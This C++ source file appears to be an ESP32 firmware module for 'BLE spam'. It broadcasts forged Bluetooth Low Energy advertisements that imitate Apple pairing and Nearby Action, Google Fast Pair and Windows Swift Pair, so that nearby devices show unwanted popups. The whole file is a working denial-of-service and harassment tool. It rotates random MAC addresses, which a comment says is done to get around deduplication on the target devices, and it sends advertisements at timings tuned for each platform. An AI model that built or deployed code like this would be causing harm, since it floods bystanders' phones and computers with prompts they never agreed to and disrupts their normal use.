#include "ble_spam.h"
#include <esp_random.h>

// ===== Internal state =====
static bool          s_running       = false;
static BLESpamMode   s_mode          = BLE_SPAM_OFF;
static uint32_t      s_packetCount   = 0;
static uint32_t      s_lastTick      = 0;
static uint8_t       s_payloadIdx    = 0;
static uint8_t       s_macRotateCnt  = 0;

// Rotation intervals: Apple needs fast pulses (40-120ms), Windows slower (180-250ms)
static const uint32_t TICK_MS_APPLE   = 80;
static const uint32_t TICK_MS_WINDOWS = 200;
static const uint32_t TICK_MS_DEFAULT = 120;

// ===== Menu items =====
const char* BLE_SPAM_MENU_ITEMS[] = {
  "Apple Pairing",
  "Apple Action",
  "Android Alert",
  "Windows Swift",
  "BLE Beacon",
  "Random All"
};
const int BLE_SPAM_MENU_COUNT = 6;

// ===== Per-platform payload templates =====

// Apple Proximity Pairing: Company ID 0x004C, SubType 0x30, 3-byte Model ID
// Format: Len | 0x16 | 0xFE25 | SubType(0x30) | CoID(0x004C) | ModelID(3B) | RSSI(1B)
static const uint8_t APPLE_PAIR_PAYLOAD[] = {
  0x10, 0x16, 0x25, 0xFE, 0x30,
  0x4C, 0x00,              // Company ID 0x004C (Apple)
  0x20, 0x05, 0x00,        // Model ID (example: AirPods-style)
  0xC9                     // RSSI offset (-55dBm -> 0xC9)
};

// Apple Nearby Action (simplified, triggers Action-style popup)
static const uint8_t APPLE_ACTION_PAYLOAD[] = {
  0x0F, 0x16, 0x25, 0xFE, 0x10,
  0x4C, 0x00,
  0x01, 0x02, 0x03, 0x04
};

// Google Fast Pair: Service UUID 0xFE2C + 3-byte Model ID
static const uint8_t ANDROID_FASTPAIR_PAYLOAD[] = {
  0x0A, 0x16, 0x2C, 0xFE,
  0x00, 0x00, 0x00,        // 3-byte Model ID (example)
  0x00, 0x00               // Extra data
};

// Windows Swift Pair (LE only): Vendor ID 0x0006, Sub Scenario 0x00, Reserved RSSI 0x80
static const uint8_t WINDOWS_SWIFT_PAYLOAD[] = {
  0x0A, 0xFF, 0x06, 0x00,
  0x03, 0x00, 0x80,
  'W', 'i', 'n'            // Display Name fragment
};

// Generic BLE Beacon (iBeacon style, filler)
static const uint8_t BEACON_PAYLOAD[] = {
  0x1A, 0xFF, 0x4C, 0x00,
  0x02, 0x15,
  0xE2, 0xC5, 0x6D, 0xB5, 0xDF, 0xFB, 0x48, 0xD2,
  0xB0, 0x60, 0xD0, 0xF5, 0xA7, 0x10, 0x96, 0xE0,
  0x00, 0x01, 0x00, 0x02, 0xC5
};

// ===== Helper: generate random MAC (unicast + locally administered bit) =====
static void generateRandomMac(uint8_t* mac) {
  for (int i = 0; i < 6; i++) mac[i] = (uint8_t)esp_random();
  mac[0] &= 0xFE;  // Clear multicast bit
  mac[0] |= 0x02;  // Set locally administered bit
}

// ===== Helper: pick payload based on mode =====
static const uint8_t* pickPayload(BLESpamMode mode, uint8_t& len) {
  switch (mode) {
    case BLE_SPAM_APPLE_PAIR:
      len = sizeof(APPLE_PAIR_PAYLOAD);
      return APPLE_PAIR_PAYLOAD;
    case BLE_SPAM_APPLE_ACTION:
      len = sizeof(APPLE_ACTION_PAYLOAD);
      return APPLE_ACTION_PAYLOAD;
    case BLE_SPAM_ANDROID_ALERT:
      len = sizeof(ANDROID_FASTPAIR_PAYLOAD);
      return ANDROID_FASTPAIR_PAYLOAD;
    case BLE_SPAM_WINDOWS_SWIFT:
      len = sizeof(WINDOWS_SWIFT_PAYLOAD);
      return WINDOWS_SWIFT_PAYLOAD;
    case BLE_SPAM_BEACON:
      len = sizeof(BEACON_PAYLOAD);
      return BEACON_PAYLOAD;
    default:
      len = 0;
      return nullptr;
  }
}

// ===== Random mode: cycle through all types =====
static BLESpamMode randomAllNext() {
  static const BLESpamMode seq[] = {
    BLE_SPAM_APPLE_PAIR,
    BLE_SPAM_APPLE_ACTION,
    BLE_SPAM_ANDROID_ALERT,
    BLE_SPAM_WINDOWS_SWIFT,
    BLE_SPAM_BEACON
  };
  s_payloadIdx = (s_payloadIdx + 1) % (sizeof(seq) / sizeof(seq[0]));
  return seq[s_payloadIdx];
}

// ===== Core: refresh payload and rotate MAC =====
static void refreshAdvertisement() {
  NimBLEAdvertising* adv = NimBLEDevice::getAdvertising();
  if (!adv) return;

  BLESpamMode activeMode = s_mode;
  if (s_mode == BLE_SPAM_RANDOM_ALL) {
    activeMode = randomAllNext();
  }

  uint8_t payloadLen = 0;
  const uint8_t* payload = pickPayload(activeMode, payloadLen);
  if (!payload || payloadLen == 0) return;

  // Important: stop advertising, swap MAC + payload, then restart immediately.
  // Changing data without stopping does not take effect on some NimBLE versions.
  adv->stop();

  // Rotate random MAC (every 1-2 packets, to bypass system deduplication)
  if (++s_macRotateCnt >= 2) {
    s_macRotateCnt = 0;
    uint8_t mac[6];
    generateRandomMac(mac);
    NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);
    NimBLEDevice::setOwnAddr(NimBLEAddress(mac, 1));  // 1 = random address type
  }

  // Set new advertising data
  NimBLEAdvertisementData advData;
  advData.addData(payload, payloadLen);
  adv->setAdvertisementData(advData);

  // Restart immediately to keep advertising continuous
  // (controller min interval is 20ms; here the pause is sub-millisecond)
  adv->start();
  s_packetCount++;
}

// ===== Public API implementation =====

void bleSpamBegin() {
  // Assumes NimBLE is already initialized (done by bleEnsureInit in main)
  NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);
}

void bleSpamStart(BLESpamMode mode) {
  if (mode == BLE_SPAM_OFF) {
    bleSpamStop();
    return;
  }
  s_mode = mode;
  s_running = true;
  s_packetCount = 0;
  s_payloadIdx = 0;
  s_macRotateCnt = 0;
  s_lastTick = millis();

  // Send immediately on start
  refreshAdvertisement();
}

void bleSpamStop() {
  if (!s_running) return;
  s_running = false;
  s_mode = BLE_SPAM_OFF;

  NimBLEAdvertising* adv = NimBLEDevice::getAdvertising();
  if (adv) adv->stop();
}

bool bleSpamIsRunning() {
  return s_running;
}

BLESpamMode bleSpamCurrentMode() {
  return s_mode;
}

const char* bleSpamModeName(BLESpamMode mode) {
  switch (mode) {
    case BLE_SPAM_APPLE_PAIR:    return "Apple Pairing";
    case BLE_SPAM_APPLE_ACTION:  return "Apple Action";
    case BLE_SPAM_ANDROID_ALERT: return "Android Alert";
    case BLE_SPAM_WINDOWS_SWIFT: return "Windows Swift";
    case BLE_SPAM_BEACON:        return "BLE Beacon";
    case BLE_SPAM_RANDOM_ALL:    return "Random All";
    default:                     return "Off";
  }
}

uint32_t bleSpamPacketCount() {
  return s_packetCount;
}

// ===== Main loop poll: interval depends on mode =====
void bleSpamPoll() {
  if (!s_running) return;

  uint32_t now = millis();
  uint32_t interval;

  if (s_mode == BLE_SPAM_APPLE_PAIR || s_mode == BLE_SPAM_APPLE_ACTION) {
    interval = TICK_MS_APPLE;      // 80ms, Apple needs fast pulses
  } else if (s_mode == BLE_SPAM_WINDOWS_SWIFT) {
    interval = TICK_MS_WINDOWS;    // 200ms, Windows slower
  } else if (s_mode == BLE_SPAM_RANDOM_ALL) {
    interval = TICK_MS_DEFAULT;
  } else {
    interval = TICK_MS_DEFAULT;
  }

  if (now - s_lastTick >= interval) {
    s_lastTick = now;
    refreshAdvertisement();
  }
}